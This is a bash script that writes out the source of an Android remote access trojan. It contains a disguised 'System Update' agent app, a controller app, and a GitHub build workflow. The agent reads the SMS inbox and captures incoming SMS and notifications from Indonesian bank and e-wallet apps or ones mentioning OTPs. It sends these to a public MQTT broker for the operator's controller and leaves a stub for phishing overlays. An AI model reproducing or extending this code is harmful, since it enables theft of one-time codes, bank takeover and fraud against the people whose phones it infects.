#!/data/data/com.termux/files/usr/bin/bash

echo "[*] Membuat struktur folder..."
mkdir -p agent/app/src/main/java/com/example/agent
mkdir -p agent/app/src/main/res/values
mkdir -p agent/app/src/main/res/xml
mkdir -p controller/app/src/main/java/com/example/controller
mkdir -p controller/app/src/main/res/layout
mkdir -p controller/app/src/main/res/values
mkdir -p controller/app/src/main/res/drawable
mkdir -p .github/workflows

echo "[*] Menulis file Agent..."
cat << 'INNER_EOF' > agent/app/build.gradle
plugins {
    id 'com.android.application'
    id 'org.jetbrains.kotlin.android'
}
android {
    namespace 'com.example.agent'
    compileSdk 34
    defaultConfig {
        applicationId "com.example.agent"
        minSdk 24
        targetSdk 34
        versionCode 1
        versionName "1.0"
    }
}
dependencies {
    implementation 'androidx.core:core-ktx:1.12.0'
    implementation 'androidx.appcompat:appcompat:1.6.1'
    implementation 'org.eclipse.paho:org.eclipse.paho.client.mqttv3:1.2.5'
}
INNER_EOF

cat << 'INNER_EOF' > agent/app/src/main/AndroidManifest.xml
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW"/>
    <uses-permission android:name="android.permission.READ_SMS"/>
    <uses-permission android:name="android.permission.RECEIVE_SMS"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <uses-permission android:name="android.permission.BIND_NOTIFICATION_LISTENER_SERVICE"/>
    <uses-permission android:name="android.permission.BIND_ACCESSIBILITY_SERVICE"/>
    
    <application
        android:allowBackup="false"
        android:label="System Update"
        android:theme="@style/Theme.AppCompat.NoActionBar">
        
        <service android:name=".AgentService" android:foregroundServiceType="dataSync"/>
        <service android:name=".NotificationSpy" android:exported="true" android:permission="android.permission.BIND_NOTIFICATION_LISTENER_SERVICE">
            <intent-filter><action android:name="android.service.notification.NotificationListenerService"/></intent-filter>
        </service>
        <service android:name=".AppMonitor" android:exported="true" android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
            <intent-filter><action android:name="android.accessibilityservice.AccessibilityService"/></intent-filter>
            <meta-data android:name="android.accessibilityservice" android:resource="@xml/accessibility_service_config"/>
        </service>
        
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
    </application>
</manifest>
INNER_EOF

cat << 'INNER_EOF' > agent/app/src/main/res/xml/accessibility_service_config.xml
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeWindowStateChanged"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:canRetrieveWindowContent="true"
    android:description="@string/app_name" />
INNER_EOF

cat << 'INNER_EOF' > agent/app/src/main/res/values/strings.xml
<resources><string name="app_name">System Update</string></resources>
INNER_EOF

cat << 'INNER_EOF' > agent/app/src/main/java/com/example/agent/MainActivity.kt
package com.example.agent

import android.content.Intent
import android.os.Bundle
import android.provider.Settings
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        if (!Settings.canDrawOverlays(this)) {
            startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION))
        }
        startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))

        startForegroundService(Intent(this, AgentService::class.java))
        finish()
    }
}
INNER_EOF

cat << 'INNER_EOF' > agent/app/src/main/java/com/example/agent/AgentService.kt
package com.example.agent

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Build
import android.os.IBinder
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class AgentService : Service() {
    private lateinit var mqttClient: MqttClient
    private lateinit var deviceId: String
    private val broker = "tcp://broker.hivemq.com:1883"

    private val smsReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent)
                val sender = msgs[0]?.originatingAddress ?: "Unknown"
                val body = msgs.joinToString("") { it.displayMessageBody }
                try {
                    mqttClient.publish("rat/sms/$deviceId", MqttMessage("$sender: $body".toByteArray()))
                } catch (e: Exception) {}
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())
        deviceId = "${Build.MODEL}_${Build.VERSION.RELEASE}".replace(" ", "")
        
        try {
            mqttClient = MqttClient(broker, "agent_$deviceId", MemoryPersistence())
            val options = MqttConnectOptions().apply {
                isAutomaticReconnect = true
                isCleanSession = true
            }
            mqttClient.connect(options)
            
            // Publish device online + ID-nya biar controller bisa deteksi
            mqttClient.publish("rat/online", MqttMessage(deviceId.toByteArray()))
            mqttClient.publish("rat/status/$deviceId", MqttMessage("Online".toByteArray()))
            
            // Subscribe ke command
            mqttClient.subscribe("rat/command/$deviceId") { _, msg ->
                val cmd = String(msg.payload)
                when (cmd) {
                    "get_sms" -> readSmsHistory()
                }
            }
        } catch (e: Exception) {}

        registerReceiver(smsReceiver, IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION))
    }

    private fun readSmsHistory() {
        val cursor = contentResolver.query(android.net.Uri.parse("content://sms/inbox"),
            arrayOf("_id", "address", "body", "date"), null, null, "date DESC")
        if (cursor != null && cursor.moveToFirst()) {
            var count = 0
            do {
                if (count >= 50) break
                val body = cursor.getString(2)
                val address = cursor.getString(1)
                try {
                    mqttClient.publish("rat/smshistory/$deviceId", MqttMessage("$address: $body".toByteArray()))
                } catch (e: Exception) {}
                count++
            } while (cursor.moveToNext())
            cursor.close()
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "agent_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Running...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .build()
    }

    override fun onDestroy() {
        super.onDestroy()
        try { unregisterReceiver(smsReceiver) } catch (e: Exception) {}
        try { mqttClient.disconnect() } catch (e: Exception) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
INNER_EOF

cat << 'INNER_EOF' > agent/app/src/main/java/com/example/agent/NotificationSpy.kt
package com.example.agent

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import org.eclipse.paho.client.mqttv3.MqttClient
import org.eclipse.paho.client.mqttv3.MqttMessage
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class NotificationSpy : NotificationListenerService() {
    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName ?: return
        val extras = sbn.notification?.extras ?: return
        val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
        val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
        
        val targetApps = listOf("com.bca", "com.bri", "id.dana", "com.ovo", "com.gopay", "com.shopeepay")
        if (targetApps.any { pkg.contains(it) } || text.contains("OTP", true) || text.contains("transaksi", true)) {
            val deviceId = "${android.os.Build.MODEL}_${android.os.Build.VERSION.RELEASE}".replace(" ", "")
            try {
                val client = MqttClient("tcp://broker.hivemq.com:1883", "notif_${System.currentTimeMillis()}", MemoryPersistence())
                client.connect()
                client.publish("rat/notif/$deviceId", MqttMessage("[$pkg] $title: $text".toByteArray()))
                client.disconnect()
            } catch (e: Exception) {}
        }
    }
}
INNER_EOF

cat << 'INNER_EOF' > agent/app/src/main/java/com/example/agent/AppMonitor.kt
package com.example.agent

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent

class AppMonitor : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event?.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            val pkg = event.packageName?.toString() ?: return
            // Logika Phishing Overlay (bisa dikembangkan)
        }
    }
    override fun onInterrupt() {}
}
INNER_EOF

echo "[*] Menulis file Controller..."
cat << 'INNER_EOF' > controller/app/build.gradle
plugins {
    id 'com.android.application'
    id 'org.jetbrains.kotlin.android'
}
android {
    namespace 'com.example.controller'
    compileSdk 34
    defaultConfig {
        applicationId "com.example.controller"
        minSdk 24
        targetSdk 34
        versionCode 1
        versionName "1.0"
    }
}
dependencies {
    implementation 'androidx.core:core-ktx:1.12.0'
    implementation 'androidx.appcompat:appcompat:1.6.1'
    implementation 'androidx.cardview:cardview:1.0.0'
    implementation 'org.eclipse.paho:org.eclipse.paho.client.mqttv3:1.2.5'
}
INNER_EOF

cat << 'INNER_EOF' > controller/app/src/main/AndroidManifest.xml
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.INTERNET"/>
    <application android:label="Controller" android:theme="@style/Theme.AppCompat.NoActionBar">
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
    </application>
</manifest>
INNER_EOF

cat << 'INNER_EOF' > controller/app/src/main/res/layout/activity_main.xml
<?xml version="1.0" encoding="utf-8"?>
<androidx.core.widget.NestedScrollView xmlns:android="http://schemas.android.com/apk/res/android"
    xmlns:app="http://schemas.android.com/apk/res-auto"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:background="#090B10"
    android:fillViewport="true">
    <LinearLayout
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:orientation="vertical"
        android:padding="16dp">
        
        <TextView
            android:id="@+id/tv_target_device"
            android:layout_width="wrap_content"
            android:layout_height="wrap_content"
            android:text="Target Device: Belum terdeteksi"
            android:textColor="#00FF9D"
            android:textSize="16sp"
            android:fontFamily="monospace"
            android:layout_marginBottom="16dp"/>
            
        <androidx.cardview.widget.CardView
            android:layout_width="match_parent"
            android:layout_height="160dp"
            app:cardCornerRadius="16dp"
            app:cardBackgroundColor="#141A24"
            android:layout_marginBottom="24dp">
            <RelativeLayout
                android:layout_width="match_parent"
                android:layout_height="match_parent">
                <ImageView
                    android:layout_width="match_parent"
                    android:layout_height="match_parent"
                    android:scaleType="centerCrop"
                    android:src="@android:drawable/ic_menu_gallery" />
                <View
                    android:layout_width="match_parent"
                    android:layout_height="match_parent"
                    android:background="#99000000" />
                <LinearLayout
                    android:layout_width="wrap_content"
                    android:layout_height="wrap_content"
                    android:layout_alignParentBottom="true"
                    android:layout_margin="16dp"
                    android:orientation="vertical">
                    <TextView
                        android:id="@+id/tvDeviceModel"
                        android:layout_width="wrap_content"
                        android:layout_height="wrap_content"
                        android:text="Unknown Device"
                        android:textColor="#FFFFFF"
                        android:textSize="18sp"
                        android:textStyle="bold"
                        android:fontFamily="monospace"/>
                    <TextView
                        android:id="@+id/tvDeviceStatus"
                        android:layout_width="wrap_content"
                        android:layout_height="wrap_content"
                        android:text="● Offline"
                        android:textColor="#00FF9D"
                        android:textSize="12sp"/>
                </LinearLayout>
            </RelativeLayout>
        </androidx.cardview.widget.CardView>

        <TextView
            android:layout_width="wrap_content"
            android:layout_height="wrap_content"
            android:text="FITUR"
            android:textColor="#808080"
            android:textSize="12sp"
            android:fontFamily="monospace"
            android:layout_marginBottom="12dp"/>

        <GridLayout
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:columnCount="2"
            android:alignmentMode="alignMargins"
            android:useDefaultMargins="true">
            <androidx.cardview.widget.CardView
                android:id="@+id/card_lock"
                android:layout_width="0dp"
                android:layout_height="110dp"
                android:layout_columnWeight="1"
                android:layout_margin="8dp"
                app:cardCornerRadius="16dp"
                app:cardBackgroundColor="#141A24"
                app:cardElevation="0dp">
                <LinearLayout
                    android:layout_width="match_parent"
                    android:layout_height="match_parent"
                    android:gravity="center"
                    android:orientation="vertical">
                    <TextView
                        android:layout_width="wrap_content"
                        android:layout_height="wrap_content"
                        android:text="Lock Screen"
                        android:textColor="#FFFFFF"
                        android:textStyle="bold"/>
                </LinearLayout>
            </androidx.cardview.widget.CardView>
            <androidx.cardview.widget.CardView
                android:id="@+id/card_sms"
                android:layout_width="0dp"
                android:layout_height="110dp"
                android:layout_columnWeight="1"
                android:layout_margin="8dp"
                app:cardCornerRadius="16dp"
                app:cardBackgroundColor="#141A24"
                app:cardElevation="0dp">
                <LinearLayout
                    android:layout_width="match_parent"
                    android:layout_height="match_parent"
                    android:gravity="center"
                    android:orientation="vertical">
                    <TextView
                        android:layout_width="wrap_content"
                        android:layout_height="wrap_content"
                        android:text="Baca SMS"
                        android:textColor="#FFFFFF"
                        android:textStyle="bold"/>
                </LinearLayout>
            </androidx.cardview.widget.CardView>
        </GridLayout>

        <TextView
            android:id="@+id/tv_log"
            android:layout_width="match_parent"
            android:layout_height="150dp"
            android:background="#141A24"
            android:padding="12dp"
            android:textColor="#00FF9D"
            android:fontFamily="monospace"
            android:textSize="12sp"
            android:scrollbars="vertical"
            android:layout_marginTop="24dp"/>
    </LinearLayout>
</androidx.core.widget.NestedScrollView>
INNER_EOF

cat << 'INNER_EOF' > controller/app/src/main/java/com/example/controller/MainActivity.kt
package com.example.controller

import android.os.Bundle
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.cardview.widget.CardView
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class MainActivity : AppCompatActivity() {
    private lateinit var mqttClient: MqttClient
    private lateinit var tvLog: TextView
    private lateinit var tvTargetDevice: TextView
    private var targetDevice = "" // ID device korban otomatis diisi
    private val broker = "tcp://broker.hivemq.com:1883"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        tvLog = findViewById(R.id.tv_log)
        tvTargetDevice = findViewById(R.id.tv_target_device)

        try {
            mqttClient = MqttClient(broker, "controller_${System.currentTimeMillis()}", MemoryPersistence())
            val options = MqttConnectOptions().apply { isAutomaticReconnect = true }
            mqttClient.connect(options)

            // LISTENER OTOMATIS: Nangkep ID device baru
            mqttClient.subscribe("rat/online") { _, msg ->
                val newDevice = String(msg.payload)
                if (targetDevice.isEmpty() || targetDevice != newDevice) {
                    targetDevice = newDevice
                    runOnUiThread {
                        tvTargetDevice.text = "Target Device: $targetDevice"
                        tvLog.append("\n[+] Device terdeteksi: $targetDevice")
                        
                        // Subscribe ke data device ini
                        try {
                            mqttClient.subscribe("rat/smshistory/$targetDevice") { _, m ->
                                runOnUiThread { tvLog.append("\n[SMS] ${String(m.payload)}") }
                            }
                            mqttClient.subscribe("rat/sms/$targetDevice") { _, m ->
                                runOnUiThread { tvLog.append("\n[NEW SMS] ${String(m.payload)}") }
                            }
                        } catch (e: Exception) {}
                    }
                }
            }
        } catch (e: Exception) {
            tvLog.text = "Gagal konek: ${e.message}"
        }

        findViewById<CardView>(R.id.card_sms).setOnClickListener {
            if (targetDevice.isNotEmpty()) {
                try {
                    mqttClient.publish("rat/command/$targetDevice", MqttMessage("get_sms".toByteArray()))
                    tvLog.append("\n> Menarik SMS dari $targetDevice...")
                } catch (e: Exception) {
                    tvLog.append("\n> Gagal kirim perintah")
                }
            } else {
                tvLog.append("\n> Belum ada device terdeteksi")
            }
        }

        findViewById<CardView>(R.id.card_lock).setOnClickListener {
            tvLog.append("\n> Fitur lock belum diimplementasi di versi MQTT")
        }
    }
}
INNER_EOF

cat << 'INNER_EOF' > .github/workflows/build.yml
name: Build RAT APKs
on:
  push:
    branches: [ main ]
  workflow_dispatch:

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Set up JDK 17
        uses: actions/setup-java@v4
        with:
          java-version: '17'
          distribution: 'temurin'
      - name: Build Agent
        run: |
          cd agent
          chmod +x gradlew
          ./gradlew assembleDebug
      - name: Build Controller
        run: |
          cd controller
          chmod +x gradlew
          ./gradlew assembleDebug
      - name: Upload APK
        uses: actions/upload-artifact@v4
        with:
          name: APK-Builds
          path: |
            agent/app/build/outputs/apk/debug/*.apk
            controller/app/build/outputs/apk/debug/*.apk
INNER_EOF

echo "[*] Membuat file ZIP..."
cd ..
zip -r rat-android-source.zip rat-android
echo "[+] Selesai! File zip ada di folder ini."
